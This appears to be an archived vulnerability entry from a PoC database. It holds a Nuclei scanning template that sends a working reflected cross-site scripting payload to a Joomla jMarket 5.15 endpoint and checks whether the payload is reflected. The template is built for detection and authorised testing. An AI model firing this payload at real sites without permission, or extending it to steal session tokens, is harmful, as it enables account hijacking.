---
title: 'joomla-jmarket-xss: Joomla jMarket 5.15 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla jMarket
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/joomla-jmarket-xss.yaml
biupoc_url: https://poc.biu.life/ti/OlYTg49q-sF0Il5662tlz8TvCrBf4In2r9Mx72Wgbidtaogzrun7mb2LTI5q16BTBMAfo_08V2pX43eG2LuHzRqK5awDC7PlRWBMzGAp9Q
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jmarket_xss/
- https://viz.greynoise.io/tags/joomla-jmarket-5-15-xss-check
---

# joomla-jmarket-xss: Joomla jMarket 5.15 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OlYTg49q-sF0Il5662tlz8TvCrBf4In2r9Mx72Wgbidtaogzrun7mb2LTI5q16BTBMAfo_08V2pX43eG2LuHzRqK5awDC7PlRWBMzGAp9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla jMarket
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: joomla-jmarket-xss

info:
  name: Joomla jMarket 5.15 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://packetstormsecurity.com/files/168581/Joomla-jMarket-5.15-Cross-Site-Scripting.html
    - https://cxsecurity.com/issue/WLB-2022100002
    - https://extensions.joomla.org/
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
  tags: packetstorm,xss,joomla,jmarket,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?option=com_jvouchers&controller=catalog-results&task=query&wajx=1&wmjx=1&tmpl=component&type=raw&crtyid=12&trucs[x][search]=gx3vt%20onfocus=alert(document.domain)%20autofocus=%20itkrzsug7w5"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "onfocus=alert(document.domain) autofocus=", "catalog-results", "joomla")'
        condition: and
# digest: 4a0a00473045022100dc81233e160b39b07b8809520053c97e403919b28bf2234ca0cb6a145e245e4302205e4ccf7e441b07103c8f22bd125c8022bd28aa9243038cf61f0408a54f4f382f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-jmarket-xss-joomla-jmarket-5-15-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-jmarket-xss-joomla-jmarket-5-15-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/joomla-jmarket-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_jmarket_xss/
- https://viz.greynoise.io/tags/joomla-jmarket-5-15-xss-check
